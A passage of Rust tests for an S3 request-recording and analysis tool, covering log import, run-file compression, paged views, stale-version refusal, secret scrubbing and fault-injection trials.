        let kept = import_file_in(&dir, &run).unwrap();
        assert_eq!(RunFile::open(Path::new(&kept)).unwrap().records.len(), 1);
        assert_eq!(origin_in(&dir, Path::new(&kept)), Origin::Elsewhere);
        let mut text = String::new();
        std::io::Read::read_to_string(&mut content_of(&run).unwrap(), &mut text).unwrap();
        assert_eq!(import_in(&dir, "ci.sonde", &text).unwrap(), kept);
        assert_eq!(import_file_in(&dir, &run).unwrap(), kept);
        // a server access log, gzip as S3 delivers logs
        let line = "79a5 lake [06/Feb/2031:00:00:38 +0000] 192.0.2.3 - 3E57 REST.GET.OBJECT t/a \"GET /lake/t/a HTTP/1.1\" 200 - 4096 4096 12 10 \"-\" \"boto3/1.34\" - x SigV4 ECDHE AuthHeader lake.s3.amazonaws.com TLSv1.3 - -\n";
        let text = line.repeat(30);
        let log = other.path().join("access.log");
        let mut gz = flate2::write::GzEncoder::new(
            std::fs::File::create(&log).unwrap(),
            flate2::Compression::default(),
        );
        gz.write_all(text.as_bytes()).unwrap();
        gz.finish().unwrap();
        let kept = import_file_in(&dir, &log).unwrap();
        assert_ne!(kept, import_file_in(&dir, &run).unwrap());
        let imported = RunFile::open(Path::new(&kept)).unwrap();
        assert_eq!(imported.records.len(), 30);
        assert_eq!(origin_in(&dir, Path::new(&kept)), Origin::Elsewhere);
        assert_eq!(import_in(&dir, "access.log", &text).unwrap(), kept);
        // nothing of the spool is left beside the runs
        let left: Vec<String> = std::fs::read_dir(&dir)
            .unwrap()
            .map(|e| e.unwrap().file_name().to_string_lossy().into_owned())
            .filter(|n| n.ends_with(".part"))
            .collect();
        assert!(left.is_empty(), "{left:?}");
        // a file that is neither is not kept, nor marked
        let junk = other.path().join("junk.txt");
        std::fs::write(&junk, "hello").unwrap();
        // said as what it is not, as `sonde import` says it; a run damaged,
        // as damaged (39.0: the parser's words and place)
        assert_eq!(
            import_file_in(&dir, &junk).unwrap_err(),
            format!("junk.txt: {}", sonde_analysis::import::NOT_A_SOURCE)
        );
        let bad = other.path().join("bad.sonde");
        std::fs::write(&bad, "{not json\n").unwrap();
        assert_eq!(
            import_file_in(&dir, &bad).unwrap_err(),
            "bad.sonde: not a sonde run (the file is damaged)"
        );
        assert_eq!(sonde_analysis::index::of(&dir).folder.imports.len(), 2);
    }

    #[test]
    fn counts_requests_not_output_and_follows_appends() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("s.sonde");
        let mut f = std::fs::File::create(&path).unwrap();
        writeln!(f, "{{\"format\":\"sonde-run\"}}").unwrap();
        writeln!(f, "{{\"id\":1}}").unwrap();
        writeln!(f, "{{\"log\":{{\"text\":\"hello\"}}}}").unwrap();
        writeln!(f, "{{\"id\":2}}").unwrap();
        write!(f, "{{\"id\":3").unwrap(); // still being written
        f.flush().unwrap();
        assert_eq!(count_records(&path), 2);
        writeln!(f, "}}").unwrap();
        writeln!(f, "{{\"log\":{{\"text\":\"bye\"}}}}").unwrap();
        // what the program was doing, looked at from inside, is no request
        writeln!(f, "{{\"usage\":{{\"time\":1,\"at\":[[0,0,1]]}}}}").unwrap();
        writeln!(f, "{{\"places\":{{\"pid\":1,\"time\":1}}}}").unwrap();
        f.flush().unwrap();
        assert_eq!(count_records(&path), 3);
        // a record written by another tool, its keys in another order
        writeln!(f, "{{\"time\":\"2026-01-01T00:00:00Z\",\"id\":4}}").unwrap();
        f.flush().unwrap();
        assert_eq!(count_records(&path), 4);
        // another run written in its place, as long or longer
        drop(f);
        let mut g = std::fs::File::create(&path).unwrap();
        writeln!(g, "{{\"format\":\"sonde-run\",\"other\":true}}").unwrap();
        for i in 0..6 {
            writeln!(g, "{{\"id\":{i}}}").unwrap();
        }
        g.flush().unwrap();
        assert_eq!(count_records(&path), 6);
    }

    #[tokio::test]
    async fn a_request_in_flight_when_a_recording_stops_is_in_the_compressed_file() {
        use tokio::io::{AsyncReadExt, AsyncWriteExt};
        // a store that answers 300 ms after it is asked
        let store = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let upstream = format!("http://{}", store.local_addr().unwrap());
        tokio::spawn(async move {
            loop {
                let (mut s, _) = store.accept().await.unwrap();
                tokio::spawn(async move {
                    let mut seen = Vec::new();
                    let mut buf = [0u8; 1024];
                    while !seen.windows(4).any(|w| w == b"\r\n\r\n") {
                        match s.read(&mut buf).await {
                            Ok(n) if n > 0 => seen.extend_from_slice(&buf[..n]),
                            _ => return,
                        }
                    }
                    tokio::time::sleep(std::time::Duration::from_millis(300)).await;
                    let _ = s
                        .write_all(b"HTTP/1.1 200 OK\r\ncontent-length: 0\r\n\r\n")
                        .await;
                });
            }
        });
        let client = s3raw::S3Client::new(
            s3raw::ClientConfig::new("target", &upstream, "eu-west-1").unwrap(),
            Arc::new(s3raw::StaticProvider(Some(s3raw::Credentials::new(
                "AKID", "secret", None,
            )))),
            RequestLog::default(),
        )
        .unwrap();
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("live.sonde");
        let header = RunHeader::new("target", &upstream, "eu-west-1", None);
        let writer = Arc::new(RunWriter::create(&path, &header).unwrap());
        let log = RequestLog::new(16);
        log.set_sink(Some(writer.clone()));
        let cfg = ProxyConfig {
            policy: Policy::Allow,
            ..Default::default()
        };
        let proxy = Proxy::start(client, log.clone(), cfg).await.unwrap();
        let mut app = tokio::net::TcpStream::connect(proxy.addr()).await.unwrap();
        // signed as an application would, with the proxy's own keys
        let (key, secret) = proxy.client_keys();
        let now = chrono::Utc::now();
        let date = now.format("%Y%m%dT%H%M%SZ").to_string();
        let headers = vec![
            ("host".to_string(), proxy.addr().to_string()),
            ("x-amz-date".to_string(), date.clone()),
            (
                "x-amz-content-sha256".to_string(),
                "UNSIGNED-PAYLOAD".to_string(),
            ),
        ];
        let auth = s3raw::sigv4::sign(
            &s3raw::sigv4::SignInput {
                method: "GET",
                canonical_uri: "/data/k",
                query: &[],
                headers: &headers,
                payload_hash: "UNSIGNED-PAYLOAD",
                region: "us-east-1",
                service: "s3",
                time: now,
            },
            &s3raw::Credentials::new(key, secret, None),
        )
        .authorization(key);
        let ask = format!(
            "GET /data/k HTTP/1.1\r\nhost: {}\r\nx-amz-date: {date}\r\n\
             x-amz-content-sha256: UNSIGNED-PAYLOAD\r\nauthorization: {auth}\r\n\r\n",
            proxy.addr()
        );
        app.write_all(ask.as_bytes()).await.unwrap();
        // the proxy has the request, the store has not answered
        tokio::time::sleep(std::time::Duration::from_millis(100)).await;
        assert!(log.list(&reqlog::Filter::default(), 10).is_empty());
        let recording = Recording {
            bare: true,
            proxy,
            path: path.clone(),
            endpoint: "target".into(),
            log,
            writer,
        };
        let (file, lost) = recording.finish().await;
        assert_eq!(Path::new(&file), path);
        assert_eq!(lost, None);
        assert!(sonde_analysis::run::is_compressed(&path));
        let s = RunFile::open(&path).unwrap();
        assert_eq!(
            s.records.len(),
            1,
            "recorded before the file was compressed"
        );
        assert_eq!(s.records[0].status, Some(200));
    }

    #[test]
    fn a_live_run_read_in_steps_then_compressed_reads_whole() {
        use reqlog::Sink;
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("grows.sonde");
        let w = RunWriter::create(&path, &RunHeader::new("ep", "http://s3", "", None)).unwrap();
        let rec = |id| reqlog::Record {
            id,
            time: chrono::Utc::now(),
            kind: "GetObject".into(),
            ..Default::default()
        };
        w.flush().unwrap();
        let p = path.to_string_lossy().into_owned();
        // read while live, with its header only
        assert_eq!(open_run(&p).unwrap().records.len(), 0);
        let live = std::fs::metadata(&path).unwrap().len();
        w.write(&rec(1));
        drop(w);
        // finished: compressed in place, still longer than what was read
        sonde_analysis::run::compress(&path).unwrap();
        assert!(std::fs::metadata(&path).unwrap().len() > live);
        assert_eq!(open_run(&p).unwrap().records.len(), 1);
    }

    /// A program that ends while its run is analysed: what was read before is no finished run's, so its view names no
    /// version. (Named, the finished file read next was another version, and the app let go of what was chosen: the
    /// demo's fix closed as it opened, 48.0.)
    #[test]
    fn a_view_read_before_its_run_ended_names_no_version() {
        use reqlog::Sink;
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("ends.sonde");
        let w = RunWriter::create(&path, &RunHeader::new("ep", "http://s3", "", None)).unwrap();
        w.write(&reqlog::Record {
            id: 1,
            time: chrono::Utc::now(),
            kind: "GetObject".into(),
            ..Default::default()
        });
        w.flush().unwrap();
        let p = path.to_string_lossy().into_owned();
        let live = analysis_stamped(&p).unwrap();
        drop(w);
        sonde_analysis::run::compress(&path).unwrap();
        assert_eq!(view_read(&p, live).unwrap().get("stamp"), None);
        // an operation chosen under it is of what it showed; the finished file's view names its version
        assert!(LIVE_SHOWN.lock().contains_key(&path));
        assert!(view_of(&p).unwrap()["stamp"].is_string());
        assert!(!LIVE_SHOWN.lock().contains_key(&path));
    }

    /// A run of `n` requests, each an operation of its own, the later
    /// the quicker; every seventh a write, one in fifty failed.
    fn many(path: &Path, n: u64) {
        use reqlog::Sink;
        let w = RunWriter::create(path, &RunHeader::new("ep", "http://s3", "", None)).unwrap();
        for i in 0..n {
            w.write(&reqlog::Record {
                id: i + 1,
                time: chrono::DateTime::from_timestamp_millis(1_700_000_000_000 + i as i64 * 100)
                    .unwrap(),
                method: if i % 7 == 0 { "PUT" } else { "GET" }.into(),
                kind: if i % 7 == 0 { "PutObject" } else { "GetObject" }.into(),
                bucket: Some("b".into()),
                key: Some(format!("data/k{i:05}").into()),
                status: Some(if i % 50 == 3 { 500 } else { 200 }),
                latency_ms: 1.0 + (n - i) as f64 / 10.0,
                rare: reqlog::Rare {
                    url: format!("http://s3/b/data/k{i:05}"),
                    ..Default::default()
                }
                .into(),
                lists: reqlog::Lists {
                    request_headers: vec![
                        reqlog::Header::new("authorization", "AWS4-HMAC-SHA256 Credential=…"),
                        reqlog::Header::new("user-agent", "aws-sdk-java/2.25"),
                    ],
                    ..Default::default()
                }
                .into(),
                ..Default::default()
            });
        }
        w.flush().unwrap();
    }

    /// Group by's table, and a key's history for the inspector.
    #[tokio::test(flavor = "multi_thread")]
    async fn a_run_splits_by_a_dimension_and_a_key_has_its_history() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("many.sonde");
        many(&path, 300);
        let p = path.to_string_lossy().into_owned();
        let v = Runs::split(p.clone(), "kind".into()).await.unwrap();
        assert_eq!(v["by"], "kind");
        assert_eq!(v["sdk"], "aws-sdk-java 2.25");
        let rows = v["rows"].as_array().unwrap();
        assert_eq!(rows.len(), 2);
        let get = rows.iter().find(|r| r["key"] == "GetObject").unwrap();
        assert!(get["errors"].as_u64().unwrap() > 0 && get["p99Ms"].is_number());
        assert!(Runs::split(p.clone(), "bucket".into()).await.is_err());
        let h = Runs::key_history(p.clone(), "b".into(), "data/k00007".into())
            .await
            .unwrap();
        let h = h.as_array().unwrap();
        assert_eq!(h.len(), 1);
        assert_eq!(h[0]["operationIndex"].as_u64(), Some(7));
        assert_eq!(h[0]["kind"], "PutObject");
        assert_eq!(h[0]["target"], "b/data/k00007");
        let none = Runs::key_history(p, "b".into(), "nope".into())
            .await
            .unwrap();
        assert_eq!(none, json!([]));
    }

    /// 34.6: the request inspector's chain of attempts and its object's coverage, and what an empty run says.
    #[tokio::test(flavor = "multi_thread")]
    async fn a_request_has_its_calls_attempts_and_its_objects_ranged_reads() {
        use reqlog::Sink;
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("ctx.sonde");
        let w = RunWriter::create(&path, &RunHeader::new("ep", "http://s3", "", None)).unwrap();
        let rec = |id: u64, status: u16, req: Vec<reqlog::Header>, resp: Vec<reqlog::Header>| {
            reqlog::Record {
                id,
                time: chrono::DateTime::from_timestamp_millis(1_700_000_000_000 + id as i64 * 100)
                    .unwrap(),
                method: "GET".into(),
                kind: "GetObject".into(),
                bucket: Some("b".into()),
                key: Some("big.parquet".into()),
                status: Some(status),
                latency_ms: 5.0,
                lists: reqlog::Lists {
                    request_headers: req,
                    response_headers: resp,
                    ..Default::default()
                }
                .into(),
                ..Default::default()
            }
        };
        let attempt = |n: u32| {
            vec![
                reqlog::Header::new("amz-sdk-invocation-id", "call-1"),
                reqlog::Header::new("amz-sdk-request", format!("attempt={n}; max=3")),
            ]
        };
        let range = |a: u64, b: u64| {
            (
                vec![reqlog::Header::new("range", format!("bytes={a}-{b}"))],
                vec![reqlog::Header::new(
                    "content-range",
                    format!("bytes {a}-{b}/1000"),
                )],
            )
        };
        w.write(&rec(12, 503, attempt(1), vec![]));
        w.write(&rec(19, 200, attempt(2), vec![]));
        let (q, a) = range(0, 599);
        w.write(&rec(20, 206, q, a));
        let (q, a) = range(400, 999);
        w.write(&rec(21, 206, q, a));
        w.flush().unwrap();
        let p = path.to_string_lossy().into_owned();
        let c = Runs::request_context(p.clone(), 19.0).await.unwrap();
        let ids: Vec<u64> = c["attempts"]
            .as_array()
            .unwrap()
            .iter()
            .map(|a| a["id"].as_u64().unwrap())
            .collect();
        assert_eq!(ids, [12, 19]);
        assert_eq!(c["attempts"][0]["status"], 503);
        assert!(c["coverage"].is_null());
        let c = Runs::request_context(p, 21.0).await.unwrap();
        assert_eq!(c["attempts"], json!([]));
        assert_eq!(c["coverage"]["size"], 1000);
        assert_eq!(c["coverage"]["readBytes"], 1200);
        assert_eq!(c["coverage"]["again"], 200);
        // an empty run's ways, the command's own first, as phrases
        let n = Runs::no_requests("s5cmd ls s3://b".into(), "ep".into());
        assert_eq!(n["ways"][0]["id"], "s5cmd");
        assert_eq!(n["ways"][0]["how"]["key"], "pointed.s5cmd");
        assert_eq!(n["head"]["key"], "noRequests.head");
    }

    #[test]
    fn a_stretch_is_the_requests_that_started_in_it_reckoned_alone() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("many.sonde");
        // one request every 100 ms
        many(&path, 100);
        let s = open_run(&path.to_string_lossy()).unwrap();
        let prices = sonde_analysis::profile::RequestPrices::default();
        // from 1 s up to (not including) 2 s: ten requests
        let v = stretch_of(&s.records, &prices, 1000.0, 2000.0);
        assert_eq!(v["summary"]["requests"], 10);
        assert_eq!(v["profile"]["startMs"], 1000.0, "its times are the run's");
        assert_eq!(v["profile"]["rate"][0]["tMs"], 1000.0);
        assert_eq!(v["signals"]["startMs"], 1000.0);
        assert!(
            v["profile"]["groups"]
                .as_array()
                .is_some_and(|g| !g.is_empty())
        );
        assert!(v["signals"]["statuses"].is_array());
        // a stretch nothing started in: a run of nothing, said as such
        let none = stretch_of(&s.records, &prices, 50_000.0, 60_000.0);
        assert_eq!(none["summary"]["requests"], 0);
    }

    #[test]
    fn the_heat_maps_cells_say_what_their_requests_met() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("many.sonde");
        // one request every 100 ms, the 4th and the 54th answered 500
        many(&path, 100);
        let s = open_run(&path.to_string_lossy()).unwrap();
        let prices = sonde_analysis::profile::RequestPrices::default();
        let v = stretch_of(&s.records, &prices, 0.0, 100_000.0);
        let heat = v["profile"]["heat"].as_array().unwrap();
        assert!(!heat.is_empty());
        let sum = |k: &str| heat.iter().map(|c| c[k].as_u64().unwrap()).sum::<u64>();
        assert_eq!(sum("n"), 100);
        assert_eq!(sum("failed"), 2);
        assert_eq!(sum("throttled"), 0);
        // each cell's p95 one of its requests' times (1.1 ms to 11 ms)
        assert!(heat.iter().all(|c| {
            let p = c["p95Ms"].as_f64().unwrap();
            (1.0..=11.0).contains(&p)
        }));
        // the view's profile has them too
        let v = view_of(&path.to_string_lossy()).unwrap();
        assert!(v["profile"]["heat"][0]["p95Ms"].is_number());
        // (a run that printed nothing: no Output tab)
        assert_eq!(v["output"], false);
    }

    #[test]
    fn a_view_is_the_first_page_of_operations_and_the_rest_come_in_ranges() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("many.sonde");
        many(&path, 1200);
        let p = path.to_string_lossy().into_owned();
        let v = view_of(&p).unwrap();
        assert_eq!(v["summary"]["requests"], 1200);
        assert_eq!(v["operationsTotal"], 1200);
        assert_eq!(
            v["operations"].as_array().unwrap().len(),
            sonde_analysis::view::PAGE
        );
        assert_eq!(v["operations"][2]["index"], 2);
        assert_eq!(v["operations"][2]["requests"], 1);
        assert!(
            v["operations"][2].get("title").is_none(),
            "said by its phrases"
        );
        assert!(v["summary"]["kinds"][0]["p99Ms"].is_number());
        // the calls a table makes: a range in its order, one operation, where
        // a request and a moment are, the row an operation stands at
        let (_, a) = analysis_of(&p).unwrap();
        let page = a.page(
            &query_of(json!({ "offset": 1000, "sort": "duration", "descending": true })).unwrap(),
        );
        assert_eq!(
            (&page["total"], &page["offset"]),
            (&json!(1200), &json!(1000))
        );
        assert_eq!(page["rows"].as_array().unwrap().len(), 200);
        assert_eq!(page["rows"][0]["index"], 1000, "the earliest took longest");
        let failed = a.page(&query_of(json!({ "failed": true, "text": "K0000" })).unwrap());
        assert_eq!(failed["total"], 1, "{failed}");
        assert_eq!(failed["rows"][0]["index"], 3);
        assert_eq!(query_of(JsonValue::Null).unwrap(), Default::default());
        assert!(query_of(json!({ "sort": "colour" })).is_err());
        assert_eq!(
            Runs::episode(p.clone(), 700.0, None).unwrap()["records"],
            json!([701])
        );
        assert_eq!(
            Runs::episode(p.clone(), 7000.0, None).unwrap(),
            JsonValue::Null
        );
        assert_eq!(
            Runs::episode_of(p.clone(), 701.0, None).unwrap(),
            Some(700.0)
        );
        assert_eq!(Runs::episode_of(p.clone(), 7001.0, None).unwrap(), None);
        let backwards = json!({ "descending": true });
        assert_eq!(
            Runs::episode_row(p.clone(), backwards.clone(), 0.0, None).unwrap(),
            1199.0
        );
        assert_eq!(
            Runs::episode_row(p.clone(), json!({ "failed": true }), 0.0, None).unwrap(),
            -1.0
        );
        let at = Runs::episodes_at(p.clone(), "2023-11-14T22:13:20.050Z".into(), None).unwrap();
        assert_eq!(at, json!([0]), "the first request was under way then");
        assert!(Runs::episodes_at(p.clone(), "then".into(), None).is_err());
    }

    #[test]
    fn a_request_of_a_run_kept_lean_is_read_from_its_file_in_full() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("lean.sonde");
        many(&path, 300);
        sonde_analysis::run::compress(&path).unwrap();
        // (runs past `LEAN_FROM` on disk are kept so)
        assert!(kept_lean(LEAN_FROM + 1, true) && !kept_lean(LEAN_FROM, true));
        assert!(
            !kept_lean(LEAN_FROM * 5, false),
            "a live file is some twenty times its compressed size"
        );
        // (and a small compressed file whose text is past it: 41.0, D-1)
        let text = std::fs::metadata(&path).unwrap().len();
        assert!(!lean_on_open(&path, text, true));
        let read = {
            use std::io::Read;
            let mut t = Vec::new();
            content_of(&path).unwrap().read_to_end(&mut t).unwrap();
            t.len() as u64
        };
        assert!(text_past(&path, read - 1) && !text_past(&path, read));
        assert!(read > text * 3, "{read} of text in {text} on disk");
        assert!(text_past(&path, text * 2), "past its size on disk");
        let lean = RunFile::open_lean(&path).unwrap();
        assert!(lean.records[41].rare().url.is_empty());
        let full = record_from_file(&path, &lean, 42).unwrap().unwrap();
        assert_eq!(full.rare().url, "http://s3/b/data/k00041");
        assert!(
            full.request_headers()
                .iter()
                .any(|h| h.name == "authorization")
        );
        assert_eq!(record_from_file(&path, &lean, 4200).unwrap(), None);
    }

    #[test]
    fn a_finished_run_is_listed_from_the_counts_kept_in_its_folders_index() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("listed.sonde");
        many(&path, 120);
        // live: counted as it grows, nothing kept
        assert_eq!(count_records(&path), 120);
        assert!(sonde_analysis::index::get(&path).counted.is_none());
        sonde_analysis::run::compress(&path).unwrap();
        assert_eq!(count_records(&path), 120);
        assert_eq!(shape_of(&path).iter().sum::<u32>(), 120);
        let kept = sonde_analysis::summary::kept(&path).expect("kept in the index");
        assert_eq!((kept.requests, kept.errors), (120, 3));
        // gone with the run
        forget(&path);
        assert!(sonde_analysis::index::get(&path).counted.is_none());
    }

    #[test]
    fn an_analysis_is_kept_until_the_file_changes() {
        use reqlog::Sink;
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("live.sonde");
        let w = RunWriter::create(&path, &RunHeader::new("ep", "http://s3", "", None)).unwrap();
        let rec = |id| reqlog::Record {
            id,
            time: chrono::Utc::now(),
            method: "GET".into(),
            kind: "GetObject".into(),
            bucket: Some("b".into()),
            key: Some(format!("k{id}").into()),
            status: Some(200),
            ..Default::default()
        };
        w.write(&rec(1));
        // (written on the writer's thread: in the file once flushed)
        w.flush().unwrap();
        let p = path.to_string_lossy().into_owned();
        let a = analysis_of(&p).unwrap().1;
        assert!(
            Arc::ptr_eq(&a, &analysis_of(&p).unwrap().1),
            "unchanged: the same analysis"
        );
        assert_eq!(a.summary.requests, 1);
        assert_eq!(view_of(&p).unwrap()["summary"]["requests"], 1);
        w.write(&rec(2));
        w.flush().unwrap();
        let b = view_of(&p).unwrap();
        assert_eq!(b["summary"]["requests"], 2, "grown: analysed again");
        assert_eq!(b["operationsTotal"], 2);
        assert!(Arc::ptr_eq(&open_run(&p).unwrap(), &open_run(&p).unwrap()));
    }

    /// The app's one scrub: Rust's, through the bridge (41.0: the app had
    /// a twin); quotes thousands deep are read no deeper than a few.
    #[test]
    fn the_app_scrubs_a_command_with_rusts_scrub() {
        assert_eq!(
            Runs::scrub_command("  TOKEN=abc ./etl --password hunter2 ".into()),
            "TOKEN=… ./etl --password …"
        );
        let deep = "'\"'".repeat(10000);
        let began = std::time::Instant::now();
        assert_eq!(Runs::scrub_command(deep.clone()).chars().count(), 30000);
        assert!(began.elapsed().as_secs() < 2);
    }

    #[test]
    fn an_operation_of_a_live_run_is_of_the_analysis_shown_not_worked_out_again() {
        use reqlog::Sink;
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("growing.sonde");
        let w = RunWriter::create(&path, &RunHeader::new("ep", "http://s3", "", None)).unwrap();
        let rec = |id| reqlog::Record {
            id,
            time: chrono::Utc::now(),
            method: "GET".into(),
            kind: "GetObject".into(),
            bucket: Some("b".into()),
            key: Some(format!("k{id}").into()),
            status: Some(200),
            ..Default::default()
        };
        w.write(&rec(1));
        w.flush().unwrap();
        let p = path.to_string_lossy().into_owned();
        assert_eq!(view_of(&p).unwrap()["operationsTotal"], 1);
        let shown = analysis_of(&p).unwrap().1;
        // the program writes on between the view and the press
        w.write(&rec(2));
        w.flush().unwrap();
        // the interface's thread is answered from the analysis the view was built from
        assert!(Arc::ptr_eq(&analysis_shown(&p, None).unwrap().1, &shown));
        assert_eq!(
            Runs::episode(p.clone(), 0.0, None).unwrap()["records"],
            json!([1])
        );
        assert!(Runs::episode(p.clone(), 1.0, None).unwrap().is_null());
        assert_eq!(Runs::episode_of(p.clone(), 2.0, None).unwrap(), None);
        // the view read again (off that thread) is what it answers from next
        assert_eq!(view_of(&p).unwrap()["operationsTotal"], 2);
        assert_eq!(Runs::episode_of(p.clone(), 2.0, None).unwrap(), Some(1.0));
        // gone with the run
        forget(&path);
        assert!(!LIVE_SHOWN.lock().contains_key(&path));
    }

    /// [`Runs::episodes`], as its blocking part answers it.
    fn page_now(path: &str, stamp: Option<&str>) -> Result<JsonValue, String> {
        Ok(analysis_at(path, stamp)?.1.page(&Default::default()))
    }

    #[test]
    fn a_page_of_a_file_written_again_since_its_view_is_refused_as_changed() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("out.sonde");
        many(&path, 30);
        sonde_analysis::run::compress(&path).unwrap();
        let p = path.to_string_lossy().into_owned();
        let v = view_of(&p).unwrap();
        let at = v["stamp"].as_str().unwrap().to_string();
        // the bridge's stamp is the view's while the file stands, and the file is whole
        let now = Runs::stamp(p.clone());
        assert_eq!(now["stamp"], json!(at));
        assert_eq!(now["complete"], true);
        assert!(Runs::stamp(dir.path().join("none.sonde").to_string_lossy().into()).is_null());
        // asked of the version the view is of: answered
        assert_eq!(
            Runs::episode(p.clone(), 3.0, Some(at.clone())).unwrap()["records"],
            json!([4])
        );
        assert_eq!(
            Runs::episode_of(p.clone(), 4.0, Some(at.clone())).unwrap(),
            Some(3.0)
        );
        // another program writes the file again (`sonde run -o`, an agent's): another run
        std::fs::remove_file(&path).unwrap();
        many(&path, 12);
        sonde_analysis::run::compress(&path).unwrap();
        assert_ne!(Runs::stamp(p.clone())["stamp"], json!(at));
        // a page, an operation, a request's operation, a row, a moment: refused, never the new file's
        let refused = |r: Result<JsonValue, String>| {
            let e: JsonValue = serde_json::from_str(&r.expect_err("refused")).unwrap();
            assert_eq!(e["kind"], "changed", "{e}");
        };
        refused(Runs::episode(p.clone(), 3.0, Some(at.clone())));
        refused(Runs::episode_of(p.clone(), 4.0, Some(at.clone())).map(|x| json!(x)));
        refused(
            Runs::episode_row(p.clone(), JsonValue::Null, 0.0, Some(at.clone())).map(|x| json!(x)),
        );
        refused(Runs::episodes_at(
            p.clone(),
            "2023-11-14T22:13:20.050Z".into(),
            Some(at.clone()),
        ));
        refused(page_now(&p, Some(&at)));
        // the view read again is of the new file, and its pages are answered
        let again = view_of(&p).unwrap();
        assert_eq!(again["operationsTotal"], 12);
        let fresh = again["stamp"].as_str().unwrap();
        assert_ne!(fresh, at);
        assert_eq!(page_now(&p, Some(fresh)).unwrap()["total"], 12);
        // a live run's pages (no stamp) are of whatever is there
        assert_eq!(page_now(&p, None).unwrap()["total"], 12);
    }
    /// A run of `command` in `dir` (a runs directory) with these
    /// records, and the trial of it under `scenario` in `dir/trials`.
    fn run_and_trial(
        dir: &Path,
        command: &str,
        cwd: Option<&Path>,
    ) -> (String, String, sonde_analysis::trial::Trial) {
        use reqlog::Sink;
        std::fs::create_dir_all(dir.join("trials")).unwrap();
        let rec = |id: u64, method: &str, op: &str, injected: Option<&str>| reqlog::Record {
            id,
            time: chrono::Utc::now(),
            method: method.into(),
            kind: op.into(),
            bucket: Some("b".into()),
            key: Some(format!("k{id}").into()),
            status: Some(if injected.is_some() { 503 } else { 200 }),
            rare: reqlog::Rare {
                injected: injected.map(String::from),
                ..Default::default()
            }
            .into(),
            ..Default::default()
        };
        let clean = dir.join("20260101-000000-job.sonde");
        let mut header = RunHeader::new("ep", "http://s3", "", Some(command.into()));
        if let Some(d) = cwd {
            header = header.ran_in(d);
        }
        let w = RunWriter::create(&clean, &header).unwrap();
        w.write(&rec(1, "PUT", "PutObject", None));
        w.write(&rec(2, "GET", "GetObject", None));
        w.write_log("clean output\n");
        w.flush().unwrap();
        // (the folder's index is there, as a recording's is: what says
        // which of its files are imports)
        sonde_analysis::index::set(&clean, sonde_analysis::index::Change::Title(None));
        let trial = dir
            .join("trials")
            .join("20260101-000000-job.slowdown.sonde");
        header.scenario = Some("slowdown".into());
        header.trial_of = Some("20260101-000000-job.sonde".into());
        let w = RunWriter::create(&trial, &header).unwrap();
        w.write(&rec(1, "PUT", "PutObject", Some("slowdown")));
        w.write(&rec(2, "PUT", "PutObject", None));
        w.write_log("trial output\n");
        w.flush().unwrap();
        let scenario = sonde_proxy::fault::scenario("slowdown").unwrap();
        let (c, t) = (
            RunFile::open(&clean).unwrap(),
            RunFile::open(&trial).unwrap(),
        );
        let mut verdict = sonde_analysis::trial::judge(&scenario, &c.records, 0, &t.records, 0);
        verdict.run = Some(trial.to_string_lossy().into_owned());
        (
            clean.to_string_lossy().into_owned(),
            trial.to_string_lossy().into_owned(),
            verdict,
        )
    }

    #[tokio::test]
    async fn a_trials_run_opens_like_any_other_and_says_what_it_is_a_trial_of() {
        let dir = tempfile::tempdir().unwrap();
        let (clean, trial, _) = run_and_trial(dir.path(), "python job.py", None);
        // open, analyse, records, record, copy and log_lines read the same run
        let view = view_of(&trial).unwrap();
        assert_eq!(view["summary"]["requests"], 2);
        assert_eq!(view["trial"]["scenario"], "slowdown");
        assert_eq!(view["trial"]["of"], "20260101-000000-job.sonde");
        assert_eq!(view["trial"]["clean"], clean.as_str());
        assert!(view.get("trials").is_none());
        let rows = Runs::records(trial.clone(), vec![1.0, 2.0]).unwrap();
        assert_eq!(rows[0]["injected"], "slowdown", "{rows}");
        assert!(rows[1].get("injected").is_none(), "{rows}");
        let full = Runs::record(trial.clone(), 1.0).await.unwrap();
        assert_eq!(full["injected"], "slowdown");
        assert!(
            Runs::copy(trial.clone(), 1.0, "curl".into(), "platform".into())
                .unwrap()
                .is_some()
        );
        // each shell its own command; a name that is no shell's is refused
        let cmd = Runs::copy(trial.clone(), 1.0, "curl".into(), "cmd".into())
            .unwrap()
            .unwrap();
        // (these records have no URL: nothing to copy, said as that shell's comment)
        assert!(cmd.starts_with("rem sonde: not copied"), "{cmd}");
        let cli = Runs::copy(trial.clone(), 1.0, "cli".into(), "powershell".into())
            .unwrap()
            .unwrap();
        assert!(cli.starts_with("aws.exe s3api "), "{cli}");
        assert!(Runs::copy(trial.clone(), 1.0, "curl".into(), "fish".into()).is_err());
        let lines = Runs::log_lines(trial.clone()).await.unwrap();
        assert!(lines.to_string().contains("trial output"), "{lines}");
        // its view says it has output before its lines are read (the Output tab from the first frame)
        assert_eq!(view_of(&trial).unwrap()["output"], true);
        // a clean run without verdicts says nothing of trials
        let view = view_of(&clean).unwrap();
        assert!(view.get("trial").is_none() && view.get("trials").is_none());
    }

    #[test]
    fn a_clean_run_with_verdicts_carries_them_and_its_list_row_marks_them() {
        let dir = tempfile::tempdir().unwrap();
        let (clean, trial, mut verdict) = run_and_trial(dir.path(), "python job.py", None);
        // (it broke: what it found is a finding of the run)
        verdict.standing = sonde_analysis::trial::Standing::Broke;
        verdict.finding = Some(sonde_analysis::trial::TrialFinding {
            why: Vec::new(),
            at: None,
            sdk: None,
            advice: None,
            callers: Vec::new(),
        });
        assert!(trial_marks(Path::new(&clean)).is_empty());
        // read before the verdicts were written: the analysis is kept, the
        // verdicts are read fresh
        let before = analysis_of(&clean).unwrap().1;
        sonde_analysis::trial::save(Path::new(&clean), std::slice::from_ref(&verdict)).unwrap();
